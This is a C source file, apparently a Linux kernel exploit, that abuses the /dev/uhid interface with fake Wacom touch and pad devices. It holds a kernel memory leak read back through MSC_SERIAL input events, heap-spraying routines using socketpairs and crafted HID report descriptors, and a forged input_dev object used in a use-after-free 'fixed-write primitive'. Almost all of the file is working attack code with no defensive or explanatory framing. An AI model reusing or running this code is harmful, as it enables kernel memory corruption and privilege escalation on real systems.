/* UAF fixed-write primitive, shared copy from wtest.c */
#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD "wacom-pair-pad"
static long now_ms(void);
static int uhid_open(void);
static int uhid_create_vendor(int fd, const char *name, const char *phys,
                              unsigned pid, const unsigned char *rdesc,
                              size_t rlen, unsigned vendor) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = vendor;
    ev.u.create2.product = pid;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    return uhid_create_vendor(fd, name, phys, pid, rdesc, rlen, WACOM_VID);
}

static int uhid_destroy(int fd);
static int uhid_input2(int fd, int inrange);
static int pump_until_start(int fd, long deadline_ms);
static int pump_drain(int fd, long deadline_ms);
#define NAME_ANCHOR "wacom-anchor"
#define MAXEV 256

static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
    while ((e = readdir(d)) && n < MAXEV) {
        if (strncmp(e->d_name, "event", 5) == 0)
            snprintf(names[n++], 16, "%s", e->d_name);
    }
    closedir(d);
    return n;
}

static int find_new_event(char old[MAXEV][16], int nold, char *out, size_t outsz,
                          long timeout_ms) {
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        char cur[MAXEV][16];
        int n = list_events(cur);
        for (int i = 0; i < n; i++) {
            int seen = 0;
            for (int j = 0; j < nold; j++)
                if (!strcmp(cur[i], old[j])) { seen = 1; break; }
            if (!seen) {
                snprintf(out, outsz, "/dev/input/%s", cur[i]);
                return 0;
            }
        }
        usleep(10000);
    }
    return -1;
}

static int read_msc_serial(int evfd, unsigned *val, long timeout_ms) {
    struct input_event ev;
    long dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        ssize_t n = read(evfd, &ev, sizeof(ev));
        if (n == (ssize_t)sizeof(ev)) {
            if (ev.type == EV_MSC && ev.code == MSC_SERIAL) {
                *val = (unsigned)ev.value;
                return 0;
            }
        } else {
            usleep(5000);
        }
    }
    return -1;
}

static int list_new_events(char old[MAXEV][16], int nold,
                           char out[8][32], int maxn) {
    char cur[MAXEV][16];
    int n = list_events(cur), k = 0;

    for (int i = 0; i < n && k < maxn; i++) {
        int seen = 0;

        for (int j = 0; j < nold; j++)
            if (!strcmp(cur[i], old[j])) { seen = 1; break; }
        if (!seen) {
            snprintf(out[k], 32, "/dev/input/%s", cur[i]);
            k++;
        }
    }
    return k;
}

static const char *hid_driver_for(unsigned pid) {
    static char drv[64];
    DIR *d = opendir("/sys/bus/hid/devices");
    char prod[8];
    struct dirent *e;

    snprintf(prod, sizeof(prod), "%04X", pid & 0xffff);
    if (!d)
        return NULL;
    while ((e = readdir(d))) {
        char path[256], link[256];
        ssize_t n;

        if (!strstr(e->d_name, "056A:") || !strstr(e->d_name, prod))
            continue;
        snprintf(path, sizeof(path), "/sys/bus/hid/devices/%s/driver", e->d_name);
        n = readlink(path, link, sizeof(link) - 1);
        if (n <= 0)
            continue;
        link[n] = 0;
        {
            char *b = strrchr(link, '/');

            snprintf(drv, sizeof(drv), "%s", b ? b + 1 : link);
            closedir(d);
            return drv;
        }
    }
    closedir(d);
    return NULL;
}

static const char *anchor_driver(unsigned index) {
    return hid_driver_for(0x2200 + index);
}

static void print_ev_node(const char *node) {
    const char *base = strrchr(node, '/');
    char path[256], buf[128];
    int fd;
    ssize_t n;

    base = base ? base + 1 : node;
    snprintf(path, sizeof(path), "/sys/class/input/%s/device/name", base);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    n = fd >= 0 ? read(fd, buf, sizeof(buf) - 1) : -1;
    if (fd >= 0) close(fd);
    if (n > 0) { buf[n] = 0; buf[strcspn(buf, "\r\n")] = 0; }
    else snprintf(buf, sizeof(buf), "?");
    printf("[i] node=%s name=\"%s\"", node, buf);
    snprintf(path, sizeof(path), "/sys/class/input/%s/device/capabilities/msc", base);
    fd = open(path, O_RDONLY | O_CLOEXEC);
    n = fd >= 0 ? read(fd, buf, sizeof(buf) - 1) : -1;
    if (fd >= 0) close(fd);
    if (n > 0) { buf[n] = 0; buf[strcspn(buf, "\r\n")] = 0; printf(" msc=%s", buf); }
    printf("\n");
}

static int leak_word(unsigned index, unsigned *val) {
    unsigned char rdesc[64];
    char old[MAXEV][16], nodes[8][32];
    int nold = list_events(old);
    int fd = -1, rc = -1, nn;
    size_t rlen = gen_rdesc(index, rdesc);

    fd = uhid_open();
    if (fd < 0)
        return -1;
    if (uhid_create(fd, NAME_ANCHOR, NULL, 0x2200 + index, rdesc, rlen) < 0)
        goto out;
    if (!pump_until_start(fd, now_ms() + 3000)) {
        printf("[-] probe did not start (index %u)\n", index);
        goto out;
    }
    {
        long dl = now_ms() + 3000;

        nn = 0;
        do {
            nn = list_new_events(old, nold, nodes, 8);
            if (nn > 0)
                break;
            usleep(20000);
        } while (now_ms() < dl);
    }
    {
        const char *drv = NULL;

        for (int t = 0; t < 50 && !drv; t++) {
            drv = anchor_driver(index);
            if (!drv)
                usleep(20000);
        }
        printf("[i] index=%u nodes=%d driver=%s\n", index, nn,
               drv ? drv : "?");
    }
    if (nn <= 0) {
        printf("[-] no evdev node for index %u\n", index);
        goto out;
    }
    pump_drain(fd, now_ms() + 1000);
    for (int i = 0; i < nn && rc; i++) {
        int evfd = open(nodes[i], O_RDONLY | O_NONBLOCK | O_CLOEXEC);

        if (evfd < 0)
            continue;
        print_ev_node(nodes[i]);
        {
            struct input_event ev;

            while (read(evfd, &ev, sizeof(ev)) == (ssize_t)sizeof(ev))
                ;
        }
        if (uhid_input2(fd, 1) < 0) {
            close(evfd);
            continue;
        }
        if (read_msc_serial(evfd, val, 700) == 0) {
            printf("[+] MSC index=%u node=%s val=%#x\n", index, nodes[i], *val);
            rc = 0;
        }
        close(evfd);
    }
    if (rc)
        printf("[-] no MSC_SERIAL for index %u\n", index);
out:
    if (fd >= 0) { uhid_destroy(fd); close(fd); }
    return rc;
}

static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

/* Pen descriptor whose ToolSerial usage array index maps to
 * uhid_device + 0x58 + 4*index (6.12.58). */
static int uhid_input2(int fd, int inrange) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    ev.u.input2.data[0] = 0x01;
    ev.u.input2.data[1] = inrange ? 1 : 0;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}


#define DEV_EVBIT 0x28UL
#define DEV_SWBIT 0xc8UL
#define DEV_SW 0x1c0UL
#define DEV_NUM_VALS 0x5e0UL
#define DEV_MAX_VALS 0x5e4UL
#define DEV_VALS 0x5e8UL

#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24

static int spray_fd[SPRAY_PAIRS][2];


static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}


static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}


static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}


static int spray_setup(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        int rcv = 1 << 20;
        spray_fd[p][0] = spray_fd[p][1] = -1;
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, spray_fd[p]) < 0) {
            perror("socketpair");
            return -1;
        }
        for (int e = 0; e < 2; e++)
            setsockopt(spray_fd[p][e], SOL_SOCKET, SO_RCVBUF, &rcv, sizeof(rcv));
        setsockopt(spray_fd[p][0], SOL_SOCKET, SO_SNDBUF, &rcv, sizeof(rcv));
    }
    return 0;
}

static int spray_fire(long n, const unsigned char *buf) {
    for (long i = 0; i < n; i++) {
        int p = (int)(i % SPRAY_PAIRS);
        if (write(spray_fd[p][0], buf, SPRAY_LEN) != (ssize_t)SPRAY_LEN)
            return -1;
    }
    return 0;
}

static int spray_spread(long n, long ms, const unsigned char *buf) {
    long step = n / 8;
    if (step <= 0)
        return spray_fire(n, buf);
    for (long k = 0; k < n; k += step) {
        long cnt = n - k < step ? n - k : step;
        if (spray_fire(cnt, buf) < 0)
            return -1;
        if (ms > 0)
            usleep((useconds_t)(ms * 1000 / 8));
    }
    return 0;
}

static void spray_release(void) {
    for (int p = 0; p < SPRAY_PAIRS; p++) {
        if (spray_fd[p][0] >= 0) {
            close(spray_fd[p][0]);
            close(spray_fd[p][1]);
            spray_fd[p][0] = spray_fd[p][1] = -1;
        }
    }
}


static const unsigned char rdesc_touch[] = {
    0x05, 0x0d, 0x09, 0x04, 0xa1, 0x01, 0x85, 0x01,
    0x05, 0x0d, 0x09, 0x22, 0xa1, 0x00,
    0x09, 0x42, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x32, 0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x05, 0x01, 0x09, 0x30,
    0x16, 0x01, 0x00, 0x26, 0xff, 0x7f,
    0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0x09, 0x31, 0x26, 0xff, 0x7f, 0x75, 0x10, 0x95, 0x01, 0x81, 0x02,
    0xc0,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x81, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0
};

static const unsigned char rdesc_pad[] = {
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x01, 0x85, 0x02,
    0x05, 0x0d, 0x09, 0x20, 0xa1, 0x02,
    0x05, 0x0d, 0x09, 0x39, 0xa1, 0x00,
    0x06, 0x0d, 0xff, 0x0a, 0x86, 0x09,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0x06, 0x0d, 0xff, 0x0a, 0x54, 0x04,
    0x15, 0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x01, 0x81, 0x02,
    0xc0, 0xc0, 0xc0
};

static void build_direct_uaf(unsigned char *buf, size_t len,
                             unsigned long long vals_target, int syn_zero) {
    unsigned long long evbit = syn_zero ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1UL << 14;
    unsigned long long sw_state = 1UL << 14;
    unsigned num_vals = 0;
    unsigned max_vals = 0x1000;

    memset(buf, 0, len);
    memcpy(buf + DEV_EVBIT, &evbit, 8);
    memcpy(buf + DEV_SWBIT, &swbit, 8);
    if (!syn_zero)
        memcpy(buf + DEV_SW, &sw_state, 8);
    memcpy(buf + DEV_NUM_VALS, &num_vals, 4);
    memcpy(buf + DEV_MAX_VALS, &max_vals, 4);
    memcpy(buf + DEV_VALS, &vals_target, 8);
}

static void dump_inputs(const char *tag) {
    FILE *f = fopen("/proc/bus/input/devices", "r");
    char line[512], block[4096];
    size_t used = 0;

    if (!f) {
        printf("[i] inputs %s: unavailable\n", tag);
        return;
    }
    block[0] = 0;
    while (fgets(line, sizeof(line), f)) {
        if (line[0] == '\n') {
            if (used && strstr(block, "uhidpair")) {
                char *p = block;

                while (*p) {
                    char *nl = strchr(p, '\n');

                    if (nl) *nl = 0;
                    printf("[i] inputs %s: %s\n", tag, p);
                    if (!nl) break;
                    p = nl + 1;
                }
            }
            used = 0;
            block[0] = 0;
            continue;
        }
        if (used + strlen(line) + 1 < sizeof(block)) {
            memcpy(block + used, line, strlen(line));
            used += strlen(line);
            block[used] = 0;
        }
    }
    if (used && strstr(block, "uhidpair")) {
        char *p = block;

        while (*p) {
            char *nl = strchr(p, '\n');

            if (nl) *nl = 0;
            printf("[i] inputs %s: %s\n", tag, p);
            if (!nl) break;
            p = nl + 1;
        }
    }
    fclose(f);
}

static int pair_create(int *out_t, int *out_p) {
    int fd_t = uhid_open(), fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0) {
        if (fd_t >= 0) close(fd_t);
        if (fd_p >= 0) close(fd_p);
        return -1;
    }
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0 ||
        uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0) {
        uhid_destroy(fd_t);
        uhid_destroy(fd_p);
        close(fd_t);
        close(fd_p);
        return -1;
    }
    {
        long t0 = now_ms();
        pump_until_start(fd_t, t0 + 1500);
        pump_until_start(fd_p, t0 + 1500);
    }
    *out_t = fd_t;
    *out_p = fd_p;
    return 0;
}


static const unsigned char hid_hdr[28] = {
    0x05,0x0d,0x09,0x04,0xa1,0x01,0x85,0x01,0x05,0x0d,0x09,0x22,0xa1,0x00,
    0x09,0x42,0x15,0x00,0x25,0x01,0x75,0x08,0x95,0x01,0x81,0x02,0x09,0x32
};

static int put_fake(unsigned char *b, unsigned off, const void *s, size_t n) {
    if (off < 28)
        return -1;
    unsigned k = (off - 28) / 258, w = (off - 28) % 258, st = 28 + k * 258;
    if (w < 3 || st + 3 > 1598)
        return -1;
    unsigned p = st + w;
    if (p + n > 1598)
        return -1;
    memcpy(b + p, s, n);
    return 0;
}

static void build_fake(unsigned char *b, size_t len, unsigned long long vals, int syn) {
    memset(b, 0, len);
    memcpy(b, hid_hdr, sizeof(hid_hdr));
    unsigned o = 28;
    while (o + 3 <= len - 2) {
        size_t d = len - 2 - (o + 3);
        if (d > 255)
            d = 255;
        b[o] = 0xfe; b[o + 1] = (unsigned char)d; b[o + 2] = 0x01;
        o += 3 + (unsigned)d;
    }
    b[len - 2] = 0xc0; b[len - 1] = 0xc0;
    unsigned long long evbit = syn ? 0x21ULL : 0x20ULL;
    unsigned long long swbit = 1ULL << 14;
    unsigned long long sw = syn ? 0 : (1ULL << 14);
    unsigned nv = 0, mv = 0x1000;
    put_fake(b, 0x28, &evbit, 8);
    put_fake(b, 0xc8, &swbit, 8);
    put_fake(b, 0x1c0, &sw, 8);
    put_fake(b, 0x5e0, &nv, 4);
    put_fake(b, 0x5e4, &mv, 4);
    put_fake(b, 0x5e8, &vals, 8);
}

static int uaf_write_once(unsigned long long target, long spray_n, int syn_zero) {
    unsigned char *rd = malloc(1600);
    int *sfd = NULL;
    int nfd = 0, fd_t = -1, fd_p = -1, rc = -1;

    if (spray_n <= 0 || spray_n > 256)
        spray_n = 96;
    sfd = calloc((size_t)spray_n, sizeof(int));
    if (!rd || !sfd)
        goto out;
    build_fake(rd, 1600, target, syn_zero);
    for (int i = 0; i < spray_n; i++) {
        int f = uhid_open();
        if (f < 0)
            break;
        sfd[nfd++] = f;
    }
    fd_t = uhid_open();
    fd_p = uhid_open();
    if (fd_t < 0 || fd_p < 0 || nfd <= 0)
        goto out;
    if (uhid_create(fd_t, NAME_TOUCH, PHYS_COMMON, 0x1101, rdesc_touch,
                    sizeof(rdesc_touch)) < 0)
        goto out;
    pump_until_start(fd_t, now_ms() + 1200);
    usleep(90000);
    if (uhid_create(fd_p, NAME_PAD, PHYS_COMMON, 0x1102, rdesc_pad,
                    sizeof(rdesc_pad)) < 0)
        goto out;
    pump_until_start(fd_p, now_ms() + 1200);
    usleep(90000);

    uhid_destroy(fd_t);
    close(fd_t);
    fd_t = -1;
    {
        cpu_set_t saved;
        int idx = 0, per = nfd / 8;

        sched_getaffinity(0, sizeof(saved), &saved);
        for (int c = 0; c < 8 && idx < nfd; c++) {
            cpu_set_t one;
            int cnt;

            CPU_ZERO(&one);
            CPU_SET(c, &one);
            sched_setaffinity(0, sizeof(one), &one);
            cnt = (c == 7) ? (nfd - idx) : per;
            for (int k = 0; k < cnt && idx < nfd; k++, idx++) {
                char nm[32];

                snprintf(nm, sizeof(nm), "cv-%d-%d", (int)target, idx);
                uhid_create_vendor(sfd[idx], nm, NULL, 0x5678, rd, 1600, 0x1234);
            }
        }
        sched_setaffinity(0, sizeof(saved), &saved);
    }
    usleep(150000);
    {
        unsigned char rep[2] = { 0x02, 0x02 };

        uhid_input_raw(fd_p, rep, sizeof(rep));
    }
    usleep(30000);
    rc = 0;
out:
    if (fd_p >= 0) { uhid_destroy(fd_p); close(fd_p); }
    if (fd_t >= 0) { uhid_destroy(fd_t); close(fd_t); }
    if (sfd) {
        for (int i = 0; i < nfd; i++)
            if (sfd[i] > 0) { uhid_destroy(sfd[i]); close(sfd[i]); }
        free(sfd);
    }
    free(rd);
    return rc;
}


